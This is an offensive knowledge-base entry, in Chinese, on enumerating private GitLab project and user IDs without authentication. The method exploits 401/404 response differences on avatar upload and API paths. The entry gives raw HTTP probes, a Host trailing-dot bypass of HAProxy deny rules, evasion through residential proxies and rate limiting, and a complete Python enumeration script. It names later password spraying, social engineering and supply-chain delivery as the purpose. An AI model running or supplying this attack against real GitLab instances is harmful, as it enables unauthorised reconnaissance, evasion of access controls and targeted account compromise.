# GitLab 私有项目 / 用户 ID 未授权存在性枚举（system uploads 401/404 差分）

## 原理

GitLab 的 `system uploads` 路由（`/uploads/-/system/project/avatar/{id}/{filename}`）处理流程是：
**先按 id 加载 Project 模型 → 再判权限 → 最后才取文件**。因此：

| 情况 | 响应 | 长度 |
|---|---|---|
| 项目存在、对匿名者私有/内部 | `401 Unauthorized`，body `Sign in or sign up before continuing.` | ~93B |
| 项目不存在（从未有 / 已删除） | `404 Not Found`，GitLab 404 页 | ~1591B |
| 项目存在但完全公开 | 正常返回图片 / 或 404，视 avatar 是否设置 | — |
| 用户未登录且实例关闭登录 | 302 → /users/sign_in | — |

关键校准：**`{filename}` 与判定无关**。把 `avatar.png` 换成从不存在的 `zzz99127.png`，只要项目 id 存在仍是 401 —— 证明判据落在 Project 模型层，排除了「文件是否存在」的 confound。这一步是这条 oracle 可信的全部理由，必须做。

同理 `/uploads/-/system/user/avatar/{id}/avatar.png` 可做用户头像侧的存在性判定（实例行为可能不同，需自测）。

## 前置条件

1. GitLab 实例开启 system uploads（默认开启）。
2. 目标项目多为 private/internal（公开项目会直接给图或 404，破坏二分）。
3. 能到达 GitLab 本体：
   - 直连源站 IP（如 `http://<ORIGIN_IP>:80`、`https://<ORIGIN_IP>:443`）；
   - 或域名正常可达。
4. 若源站前有 HAProxy/边缘 ACL 对正常 Host 显式 deny（固定长度 403），用 **Host 尾点旁路**：
   `Host: gitlab.example.com.`（注意末尾的点）。详见 kb 条目
   `haproxy-host-trailing-dot-bypass-explicit-deny-gitlab-login`。
5. 有 WAF/风控的目标建议每个请求换住宅出口（同地区），限速 ≤1 req/2s，否则中途会被静默封禁，
   表现为大量超时或统一 403，容易被误读成「枚举结束」。

## 第 0 步：确认打到的确实是 GitLab 登录面

```http
GET /users/sign_in HTTP/1.1
Host: gitlab.example.com.
Connection: close

```

判据：`200 OK`、`<title>Iniciar sesión · GitLab</title>`（或对应语言）、表单含
`user[login]` / `user[password]`。对照：正常 Host 若返 93B 的
`403 Forbidden`（HAProxy「Request forbidden by administrative rules」），说明边缘 ACL 存在且尾点旁路有效。

## 第 1 步：四点定性（30 秒，必须先做）

```http
GET /uploads/-/system/project/avatar/1/avatar.png HTTP/1.1
Host: gitlab.example.com.
Connection: close
```
→ 期望 `401` / 93B / `Sign in or sign up before continuing.`（id 1 存在且私有）

```http
GET /uploads/-/system/project/avatar/1/zzz99127.png HTTP/1.1
Host: gitlab.example.com.
Connection: close
```
→ **仍 401 / 93B**（关键：与文件名无关 → 模型级校验）

```http
GET /uploads/-/system/project/avatar/9/avatar.png HTTP/1.1
Host: gitlab.example.com.
Connection: close
```
→ `404` / 1591B（该 id 不存在，形成二分）

```http
GET /uploads/-/system/project/avatar/999999/avatar.png HTTP/1.1
Host: gitlab.example.com.
Connection: close
```
→ `404` / 1591B（远超历史最大 ID 的上限阴性对照）

只有 ①②③④ 全部符合，才继续批量。

## 第 2 步：批量枚举项目库存

```python
#!/usr/bin/env python3
"""GitLab project-id existence oracle. 只读 GET，按 401/404 二分。"""
import argparse, json, time, sys
import requests

def probe(s, base, pid, host_hdr, fname="avatar.png"):
    url = f"{base}/uploads/-/system/project/avatar/{pid}/{fname}"
    try:
        r = s.get(url, headers={"Host": host_hdr}, timeout=15, allow_redirects=False)
        return {"id": pid, "status": r.status_code, "len": len(r.content)}
    except Exception as e:
        return {"id": pid, "status": -1, "len": 0, "err": str(e)[:80]}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="http://<ORIGIN_IP>:80 或 https://<GITLAB_HOST>")
    ap.add_argument("--host", default=None, help="Host 头（尾点旁路用），如 gitlab.example.com.")
    ap.add_argument("--ranges", default="1-1000", help="1-1000 或 1-500,2000-2500")
    ap.add_argument("--delay", type=float, default=2.0)
    ap.add_argument("--proxy", default=None, help="socks5://user:pass@host:port")
    ap.add_argument("--out", default="enum.jsonl")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False                      # 关键：别被本机系统代理污染
    if a.proxy:
        s.proxies = {"http": a.proxy, "https": a.proxy}

    ids = []
    for part in a.ranges.split(","):
        lo, _, hi = part.partition("-")
        ids += list(range(int(lo), int(hi or lo) + 1))

    exists, holes, noise = [], [], []
    with open(a.out, "w") as f:
        for pid in ids:
            rec = probe(s, a.base, pid, a.host)
            f.write(json.dumps(rec) + "\n")
            if rec["status"] == 401:
                exists.append(pid)
            elif rec["status"] == 404:
                pass
            else:
                noise.append(rec)
            time.sleep(a.delay)

    mx = max(exists) if exists else None
    holes = [i for i in range(1, (mx or 0) + 1) if i not in exists]
    print(f"exists(401)={len(exists)}  max_id={mx}")
    print(f"deleted holes inside 1..{mx}: {holes}")
    print(f"noise(non 401/404)={len(noise)} -> {noise[:5]}")

if __name__ == "__main__":
    main()
```

实测口径（同一实例 1..3495 采样）：`exists=293`、`max_id=308`、309 以上全 404、
1..308 内 15 个删除空洞 `[9,12,34,66,77,85,99,126,156,158,166,180,181,182,263]`。
读法：293 = 现存私有项目数；308 = 历史最大项目 ID（含已删）；空洞 = 被删除的项目。
这足以侧写实例规模、增长节奏与「有多少个内部项目值得后续定向口令喷洒/社工」。

## 第 3 步：同语义扩展到用户 ID oracle（未认证）

```http
GET /api/v4/users/1/projects HTTP/1.1
Host: gitlab.example.com.
```
→ `200` / 2B / `[]`（用户存在，无可见项目）

```http
GET /api/v4/users/5000/projects HTTP/1.1
Host: gitlab.example.com.
```
→ `404` / 32B / `{"message":"404 User Not Found"}`

`/api/v4/users/{id}/events`、`/gpg_keys`、`/status` 同构（存在→200，含空数组；不存在→404 `User Not Found`）。
用途：枚举实例员工/机器人账号数量与 ID 区间，为后续针对性的口令喷洒准备用户名集合。
注意 `200` 但 body 为空数组才算「存在」，要先确认该实例确实返回 `[]` 而不是 403/401。

## 阴性对照（本案实测，别再重复踩）

| 路径 | 结果 | 含义 |
|---|---|---|
| `GET /api/v4/projects/1` vs `/api/v4/projects/999999` | 均 `404 / 35B {"message":"404 Project Not Found"}` | REST 项目接口**没有**存在性差分，别拿它枚举 |
| `GET /api/v4/projects/1/members/all` vs `/999999` | 均 `401 / 30B` | 成员面无差分 |
| GraphQL `/api/graphql` 查项目 | 需 `fullPath`（路径而非 ID） | 不能拿 ID 枚举 |
| 匿名读项目名/成员/仓库内容 | 全阴性 | 本条只泄露存在性与规模，不泄露内容；不要过度承诺 |

## 失败时的常见原因

- **全部 403 且长度固定**：没做 Host 尾点旁路，或尾点被 WAF 规范化掉；换 `Host: gitlab.example.com:80` / `:443` 变体再试。
- **全部 404**：打到的不是 GitLab（默认 vhost / 其它服务），或 system uploads 被显式关闭（`/uploads/` 整体被 deny）。
- **全部 401 不管 id**：实例把**所有** `/uploads/` 请求都交给统一登录墙（例如前置反向代理鉴权），此时没有模型级差分，oracle 不成立。
- **中途大面积超时/403**：源 IP 被限速或封禁；降速到 ≥2s/请求并换住宅出口重跑（已采到的 ID 用 jsonl 断点续跑）。
- **`avatar.png` 401 但换名字变 404**：说明该实例先校验文件（老版本或反向代理静态层），本 oracle 不适用，改用 `/uploads/-/system/user/avatar/` 或其它模型路由自测。

## 影响与后续动作

价值在于「把被边缘 ACL 封死的内部 GitLab 的私有资源存在性/规模挖出来」，为后续定向口令喷洒、
社工、供应链投递提供目标集与项目 ID。属于 low 级信息泄露：不直接给凭据、不给数据，但显著降低后续攻击成本。
不要据此声称可读仓库内容——本案已实测阴性。